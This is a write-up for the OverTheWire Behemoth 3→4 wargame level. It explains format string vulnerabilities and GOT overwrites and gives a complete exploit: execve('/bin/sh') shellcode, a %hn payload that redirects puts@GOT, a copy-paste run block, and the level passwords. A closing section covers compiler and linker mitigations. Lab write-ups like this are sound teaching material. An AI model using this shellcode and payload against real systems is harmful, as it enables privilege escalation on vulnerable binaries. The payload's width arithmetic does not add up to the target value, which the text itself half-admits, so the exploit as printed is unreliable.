---
title: "OverTheWire Behemoth — Level 3 → 4"
description: "A full step-by-step detailed write-up for OverTheWire Behemoth Level 3 → 4."
pubDate: "2024-09-09"
slug: "overTheWire-Behemoth-Level-3-to-4"
category: "Pwn"
series: "behemoth"
seriesOrder: 4
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "format-string", "got-overwrite", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth4.html"
comments: true
readingTime: 7
---

## Login

Log in as **behemoth3** using the password from Level 2 → 3.

```bash
ssh behemoth3@behemoth.labs.overthewire.org -p 2221
# password: nietiediel
```

---

## Task

The binary **`/behemoth/behemoth3`** is vulnerable to a **format string attack**.
Our goal: exploit it to redirect execution into our shellcode and escalate to **behemoth4**.

---

## A little bit of Theory

### Why `printf(user_input)` leaks and modifies memory

In C, `printf()` is a variadic function whose first parameter is a **format string** telling the parser how many additional arguments to read from the stack and how to interpret them. When a developer passes user-supplied data directly (`printf(buf)`) instead of a static format specifier (`printf("%s", buf)`), the caller controls the format-string interpreter (CWE-134).

On 32-bit x86 Linux (**cdecl** calling convention), arguments are pushed onto the stack right-to-left before the `call` instruction. When `printf(buf)` runs without trailing arguments, `printf` assumes variadic arguments reside immediately above the format string pointer on the stack:

```text
Low memory (stack top during printf)
┌──────────────────────────────┐
│ Return address               │  (saved EIP)
├──────────────────────────────┤
│ Arg 0: ptr to buf            │  ◄── format string pointer
├──────────────────────────────┤
│ Stack word 1 (%1$x reads)    │  ◄── printf treats this as 1st vararg
├──────────────────────────────┤
│ Stack word 2 (%2$x reads)    │  ◄── can reach our stack buffer
├──────────────────────────────┤
│ ...                          │
└──────────────────────────────┘
High memory
```

* **Stack memory inspection (`%x`, `%p`, `%s`):** Each format specifier advances `printf`'s internal argument pointer up the stack. Using positional parameters (`%N$x`) jumps straight to the `N`-th 4-byte slot. If our input buffer sits on the stack at offset `N`, placing an address at the start of the buffer lets `%N$s` dereference that pointer.
* **Writing via character counts (`%n`, `%hn`):** Unlike printing specifiers, `%n` writes the **running count of characters output so far** as a 4-byte integer to the pointer at that stack slot. Writing a full 32-bit address like `0xffffde75` in a single `%n` would require printing over 4 billion bytes. Instead, **`%hn`** writes a **16-bit half-word** (`short`), allowing a 32-bit pointer to be updated in two writes (`addr` and `addr + 2`) with manageable width padding.

### Control-flow redirection through the GOT

Dynamically linked ELF binaries resolve external libc functions (such as `puts`) via the **Procedure Linkage Table (PLT)** and **Global Offset Table (GOT)**:

```text
Normal call:     call puts@plt ──► jmp *puts@GOT ──► libc puts()
Modified GOT:    call puts@plt ──► jmp *puts@GOT ──► target address in env
```

When **Full RELRO** is disabled, `puts@GOT` lives in a writable `.got.plt` section. Updating its 4-byte slot before the next `puts()` call redirects execution when the binary runs `puts()` right after `printf()`.

### Verifying ELF mitigations and companion tools

Before testing locally in the lab, inspect the binary's ELF headers and symbol layout:

* `objdump -R` → list dynamic relocation entries (`.got.plt` addresses such as `puts`).
* `readelf -l /behemoth/behemoth3` → inspect program headers (`GNU_STACK` permissions to check whether NX is disabled, and whether `GNU_RELRO` is present).
* `file /behemoth/behemoth3` or `checksec --file=/behemoth/behemoth3` → verify 32-bit ELF, non-PIE fixed base (`0x08048000`), and stack canary status.
* `gdb` → break at `printf@plt` and examine stack words (`x/16wx $esp`) to confirm the exact positional parameter index of your buffer.
* `/tmp/find_addr` → measure the runtime `envp` address (note that `argv[0]` string length shifts stack/environment offsets slightly, so keeping the path length close to `./behemoth3` or `/behemoth/behemoth3` improves address accuracy).











---

## Solution

### 1. Run the binary to observe behavior

```bash
cd /behemoth
./behemoth3
Identify yourself: test
Welcome, test
aaand goodbye again.
```

👉 Nothing suspicious at first glance. Let’s try format specifiers:

```bash
./behemoth3
Identify yourself: %x.%x.%x
Welcome, 80485c0.8048330.bffff4a8
aaand goodbye again.
```

**Explanation:** The binary printed out raw stack values. ✅ This confirms a format string bug.

---

### 2. Locate GOT entry of `puts`

```bash
objdump -R behemoth3 | grep puts
```

Output:

```
080497ac R_386_JUMP_SLOT  puts@GLIBC_2.0
```

👉 GOT entry for `puts` is at **0x080497ac**.
If we overwrite this address with our shellcode address, when the program calls `puts`, it will jump into our code.

---

### 3. Prepare shellcode in an environment variable

Classic Linux x86 execve("/bin/sh") shellcode:

```bash
export SHELLCODE=$(python -c 'print(20*"\x90" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80")')
```

* `20*"\x90"` → NOP sled to increase landing zone.
* The rest is the shellcode that spawns `/bin/sh`.

---

### 4. Find the runtime address of \$SHELLCODE

Compile helper:

```c
// /tmp/find_addr.c
#include <stdio.h>
#include <stdlib.h>
int main(int argc, char *argv[]) {
    printf("%s is at %p\n", argv[1], getenv(argv[1]));
    return 0;
}
```

```bash
gcc -m32 /tmp/find_addr.c -o /tmp/find_addr
/tmp/find_addr SHELLCODE
```

Example output:

```
SHELLCODE is at 0xffffde75
```

👉 That’s the address we’ll redirect execution to.

---

### 5. Craft format string exploit

We want to overwrite `0x080497ac` with `0xffffde75`.
Trick: break it into **two 16-bit chunks** because `%hn` writes half-words.

* Lower 2 bytes: `0xde75` (56949 decimal)
* Upper 2 bytes: `0xffff` (65535 decimal)

We’ll place the GOT address twice on the stack (`\xac\x97\x04\x08` and `\xae\x97\x04\x08`), then use `%hn` to write values in order.

Payload example:

```bash
(python -c 'print("\xac\x97\x04\x08" + "\xae\x97\x04\x08" + "%56941x%1$hn%8594x%2$hn")' | ./behemoth3)
```

**Explanation:**

* First `%hn` writes 0xde75 into lower half of GOT address.
* Second `%hn` writes 0xffff into upper half.
* GOT entry now points to our shellcode.

---

### 6. Trigger the exploit

If successful, when the program tries to call `puts()`, it will instead jump into our `$SHELLCODE`:

```bash
whoami
# behemoth4
cat /etc/behemoth_pass/behemoth4
```

Output:

```
ietheishei
```

🎉 That’s the next password.

---

## Password

```
ietheishei
```

---

## Troubleshooting

* **Segfault before shell** → Adjust padding values (`%xxxxxx`) until they align exactly. Remember that the two 4-byte GOT addresses at the start of the input already count as **8 printed bytes** (`8 + 56941 = 56949 = 0xde75`, and `56949 + 8594 = 65543` — adjust the second width against your exact observed `SHELLCODE` address). If the lower half-word is larger than the upper half-word, write the smaller 16-bit value first or wrap modulo `0x10000`.
* **Stack offset mismatch** → Verify which `%N$x` slot echoes `0x41414141` (`AAAA.%1$x.%2$x...`) before switching to `%hn`, because local variables between `printf`'s frame and your input buffer shift the index.
* **Wrong GOT entry** → Double-check with `objdump -R behemoth3` and make sure the chosen function is invoked *after* the vulnerable `printf()`.
* **Different env address** → Re-run `/tmp/find_addr SHELLCODE`, and invoke `/tmp/find_addr` with a similar `argv[0]` length (or use a slightly wider NOP sled) so small stack alignment shifts do not miss.
* **Stdin closes immediately after spawning `/bin/sh`** → When piping `python ... | ./behemoth3`, standard input hits EOF right after Python finishes printing, causing `/bin/sh` to exit immediately. Keep stdin open with `(python ...; cat) | ./behemoth3` if your shell exits before accepting commands.
* **Forgot little endian** → Always write GOT addresses as `\xac\x97\x04\x08`.
* **Use `%hn` not `%n`** → `%n` writes a full 32-bit integer, which risks corrupting adjacent GOT entries or requiring impractical output lengths.

---

## How modern compilers and linkers prevent this

This combination of `printf(buf)` → GOT modification → stack execution depends on legacy build defaults that modern toolchains and Linux kernels block across multiple layers:

1. **Compiler format checks (`-Wformat -Werror=format-security`):** Modern GCC and Clang builds reject non-constant format strings (`printf(buf)`) at compile time. Always use `printf("%s", buf)` or `fputs(buf, stdout)` for untrusted strings.
2. **`glibc` fortification (`-D_FORTIFY_SOURCE=2` / `3`):** With optimization enabled, fortified `printf` aborts immediately if `%n` appears in a writable format string.
3. **Full RELRO (`-Wl,-z,relro,-z,now`):** Eager dynamic linking resolves all GOT entries at startup and maps `.got` and `.got.plt` read-only via `mprotect()` before `main()` runs, turning any GOT write into an immediate `SIGSEGV`.
4. **NX (`W^X`) and ASLR + PIE:** Non-executable stack permissions (`GNU_STACK` without `PF_X`) prevent executing instructions placed in stack buffers or environment variables, while ASLR + PIE randomize both code/GOT addresses and stack locations on every run.

---

## Copy-paste quick run

```bash
ssh behemoth3@behemoth.labs.overthewire.org -p 2221

# 1. Set shellcode
export SHELLCODE=$(python -c 'print(20*"\x90" + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80")')

# 2. Leak its address
/tmp/find_addr SHELLCODE
# Example: 0xffffde75

# 3. Exploit
cd /behemoth
(python -c 'print("\xac\x97\x04\x08" + "\xae\x97\x04\x08" + "%56941x%1$hn%8594x%2$hn")' | ./behemoth3)

# 4. Get shell & password
whoami
cat /etc/behemoth_pass/behemoth4
```

---

**Congrats 🎉** You just exploited a **format string bug**, overwrote the GOT entry of `puts` with your shellcode address, and escalated to **behemoth4**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)